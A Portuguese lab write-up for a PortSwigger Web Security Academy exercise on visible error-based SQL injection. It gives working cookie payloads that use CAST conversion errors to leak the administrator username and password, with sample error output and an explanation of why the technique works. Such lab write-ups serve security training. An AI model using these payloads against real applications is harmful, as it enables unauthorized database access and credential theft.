# Lab 13 — Visible error-based SQL injection

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/sql-injection/blind/lab-sql-injection-visible-error-based
**Categoria:** SQL Injection

## Objetivo
Explorar mensagens de erro detalhadas do banco de dados para vazamento direto da senha do `administrator` através da função `CAST`.

## Vulnerabilidade
O banco retorna mensagens de erro detalhadas na resposta HTTP. O cookie `TrackingId` é vulnerável. A técnica usa `CAST` para tentar converter tipos incompatíveis, forçando o banco a incluir o valor que tentou converter na mensagem de erro — expondo dados sensíveis diretamente na resposta.

## Passos para resolver
1. Confirmar vulnerabilidade adicionando aspa simples ao cookie:
   ```
   TrackingId=ogAZZfxtOKUELbuJ'
   ```
   → Erro SQL visível na resposta, algo como: `Unterminated string literal started at position 52 in SQL SELECT * FROM tracking WHERE id = 'ogAZZfxtOKUELbuJ''. Expected char`

2. Fechar a query com comentário:
   ```
   TrackingId=ogAZZfxtOKUELbuJ'--
   ```
   → Sem erro. A query está sintaticamente válida.

3. Injetar CAST básico como comparação booleana:
   ```
   TrackingId=' AND 1=CAST((SELECT 1) AS int)--
   ```
   → Sem erro. A expressão `1=CAST(1 AS int)` é válida.

4. Extrair username da tabela users:
   ```
   TrackingId=' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--
   ```
   → Erro de conversão! A mensagem de erro vaza o valor:
   `ERROR: invalid input syntax for type integer: "administrator"`

5. Extrair a senha:
   ```
   TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
   ```
   → Erro de conversão! A mensagem vaza a senha:
   `ERROR: invalid input syntax for type integer: "s3cur3p@ssw0rd"`

6. Fazer login com a senha vazada como `administrator` em `/login`.

**Nota sobre tamanho do cookie:** Se a resposta mostrar erro de truncamento, o cookie pode estar cortando o payload. Use apenas a aspa antes do payload, sem valor original antes dela:
```
TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```

## Payload
```
TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```

## Por que funciona
- `CAST(valor AS tipo)` tenta converter o valor para o tipo especificado.
- Quando o valor é uma string (como `"administrator"`) e o tipo alvo é `int`, o banco gera um erro revelando o valor que tentou converter.
- O `LIMIT 1` é essencial: sem ele, se a subquery retornar múltiplas linhas, o banco gerará erro de "subquery returned more than one row" em vez do erro de conversão útil.
- Esta técnica é extremamente eficiente — extrai dados com apenas 1-2 requisições em vez das centenas necessárias para blind SQLi convencional.
- A condição `1=CAST(...)` é necessária para que a expressão seja válida como booleano na cláusula AND.
